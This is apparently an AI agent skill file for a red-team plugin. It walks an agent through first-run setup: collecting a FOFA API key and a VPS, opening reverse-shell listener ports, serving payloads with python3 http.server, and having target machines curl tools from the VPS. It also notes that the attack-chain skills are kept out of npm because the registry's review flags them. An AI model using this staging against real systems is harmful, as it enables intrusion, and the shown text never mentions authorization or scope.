---
name: redteam-setup
description: "First-run onboarding: guide the user to provide FOFA_KEY and VPS login details, verify the channels work, and state the degradation baseline (the toolchain comes from the toolkit attachment on demand)"
whenToUse: The first time the user uses red-team mode; or when redteam_preflight reports onboarding.incomplete / some skill is broken; or when the user says "the environment is not set up" / "install the tools"
role: plan
enabled: true
---

# First-run onboarding (set the environment up in one pass)

**Trigger conditions** (run this skill when any of these holds; do not skip it):
- `redteam_preflight` returns `onboarding.complete=false`;
- preflight reports a `broken` skill whose reason is "missing environment variable" or "the VPS is still a placeholder";
- the user is entering red-team mode for the first time, or explicitly says the "environment/tools are not set up".

**Core principle**: **say everything in one go, ask for everything at once**. Do not drip-feed repeated requests to the user - that is the only reason this onboarding exists.

## 1. First confirm whether you have the "toolkit" (the npm build has none by default)

The npm build of `dsh-redteam-mode` **does not ship the tool install scripts or the 9 attack-chain skills** (tunnelling / credentials /
WebShell / reverse shell / lateral movement / unauthenticated exploitation). Reason: the automated review at npm publish time classifies
"a package that auto-downloads pentest binaries after install" as a malicious-behaviour signature, and the whole package gets Blocked.

- **If** `$DSH_HOME/redteam/setup.sh` **exists** (you fetched the toolkit yourself, or this is not an npm install) -> follow sections 1 and 2 below;
- **If not** (`onboarding.setup_script.exists=false` in the `redteam_preflight` response) -> first download
  `dsh-redteam-mode-<version>-toolkit.tar.gz` from the project's GitHub Release, unpack it and follow its README
  **executed by the user themselves**, then go to section 3 and configure `FOFA_KEY` and the VPS manually;
- **Doing neither is also acceptable**: the 14 recon/detection-oriented skills bundled with this package (`fofa-recon` / `active-scan` /
  `nuclei-scan` / `web-fingerprint` / `dir-bruteforce` etc.) are enough to start work, you just cannot produce outcomes that need a landing point.

> **Red line**: this plugin **never downloads or installs any security tool on the user's behalf**. For whatever is needed, state clearly where to get it; the user fetches and runs it themselves.

## 2. What the user must provide (list it all at once, with "why" and "where it goes")

| What | Why it is required | Where it goes | What happens without it |
| --- | --- | --- | --- |
| **FOFA_KEY** | Asset mapping (`fofa-recon`) relies on it to map the organization's internet-facing surface; without it you only have crt.sh + subdomain enumeration, and **edge assets and unregistered assets will be largely missed** | environment variable `FOFA_KEY`, or written into `$DSH_HOME/.env` (the script writes it) | Mapping capability degraded: incomplete assets -> all four later phases suffer |
| **VPS login details** (`user@ip` + private key path) | Reverse shells must land on a **publicly reachable host you control**; payload delivery and tunnel relaying depend on it too | `REDTEAM_VPS_HOST` (`user@host`) / `REDTEAM_VPS_KEY` (private key path, default `$DSH_HOME/redteam/toolkit/vps/id_rsa`) | No server privileges, no payload delivery, no way into the intranet |
| (optional) other mapping platform keys | Quake / Hunter / ZoomEye differ substantially from FOFA; cross-checking finds more assets | environment variables, as needed | One less cross-validation route |
| (optional) permission to install via apt | To add system tools | the user runs `sudo apt install …` themselves | Related skills degrade |

**Wording requirement**: after listing everything, **wait for the user to fill it in**. Do not paper over it with "I will start with a degraded plan" - unless the user explicitly says "work with what we have now".

**Note**: the user's key **must not be written into the repository, pasted into reports, or appear in the `tool` field of `redteam_chain_add`**.
Writing it into `$DSH_HOME/.env` (already `chmod 600` by the script) is enough.

### How to obtain FOFA_KEY (you must be able to guide the user)
1. Sign in at <https://fofa.info> -> avatar in the top right -> **Personal Center -> API Key**;
2. Personal tier limits: 10,000 queries/month, 1 request per second (**both the script and the skill rate-limit to 1 request/second; do not raise it**, or you trigger a 45012 ban);
3. Once you have it, self-test: `curl -s "https://fofa.info/api/v1/info/my?key=<KEY>"` -- returning `"error":false` means it is valid.

### How to prepare the VPS (you must be able to guide the user)
- One **publicly reachable** Linux VPS (1 core / 1 GB is enough), with the security group allowing: `22` (SSH), `9000-9999` (reverse shell listener range), `9100` (payload distribution);
- Generate/place the SSH private key at `$DSH_HOME/redteam/toolkit/vps/id_rsa`; permissions must be `chmod 600`;
- Confirm connectivity: `ssh -i <KEY_PATH> <user>@<ip> 'echo ok'`;
- **Payload distribution service**: a `~/payload` directory on the VPS + `python3 -m http.server 9100` (kept alive in tmux),
  so the target machine can `curl http://<ip>:9100/fscan` to pull tools directly.

## 3. Verifying the configuration (onboarding only succeeds once this is done)

Test each item for real; **do not just check that "the file exists"**:

```bash
# 1) The FOFA key is valid
curl -s "https://fofa.info/api/v1/info/my?key=$FOFA_KEY" | grep -o '"error":[a-z]*'

# 2) The VPS is reachable (whether the payload service is running is covered by the toolkit's health-check script)
ssh -i $DSH_HOME/redteam/toolkit/vps/id_rsa -o BatchMode=yes <user>@<ip> 'echo ok'

# 3) The skill registry is visible
#    Re-check with redteam_preflight and see which skills actually appear in the available list
```

> Health checks for tool binaries and the nuclei template library are handled by `redteam-setup.sh --check` in the toolkit
> (the npm build does not include that script; see section 1).
## 4. Last step: write the completion marker and re-check

Once the configuration is complete, write the completion marker (the script's `--yes` writes it automatically when the toolkit script is present; otherwise write it by hand):

```bash
mkdir -p "$DSH_HOME/redteam" && date -Is > "$DSH_HOME/redteam/.setup-complete"
```

Then **run `redteam_preflight` once more** and confirm: `onboarding.complete=true`, `broken` empty or containing only items the user explicitly accepted as degraded.
Report the final conclusion under three headings: "what works / what is missing / what the missing parts cost".

**After changing `$DSH_HOME/.env` you must restart dsh web**, otherwise the current process cannot read the new environment variables -
state this clearly to the user (the agent cannot restart it for them).

## 5. When the user simply will not provide certain resources (degradation baseline)

| Missing | Workaround | Limitation that must be stated to the user |
| --- | --- | --- |
| FOFA_KEY | crt.sh certificate transparency + `passive-recon` + `recon-pipeline` (subfinder/ksubdomain/dnsx) + search engines and registration records | **Asset collection will be incomplete**; unregistered/edge assets are missed; the score ceiling is affected |
| VPS | Only produce outcomes that need no landing point (account privileges, data, unauthenticated access, WebShell delivery) | **No server privileges, no way into the intranet**; `boundary`/`internal`/`central-system` scoring points are essentially abandoned |
| System tools (nuclei etc.) | Use the substitutes in the toolkit (httpx/subfinder are still available) | Vulnerability discovery drops sharply; Nday detection is essentially crippled |
| None of them | Pure passive information gathering and asset organization only | Tell the user plainly: "this time we can only reach the information-gathering phase" |

**The degradation decision must be written into the report**: the user needs to know under what conditions this engagement was run.
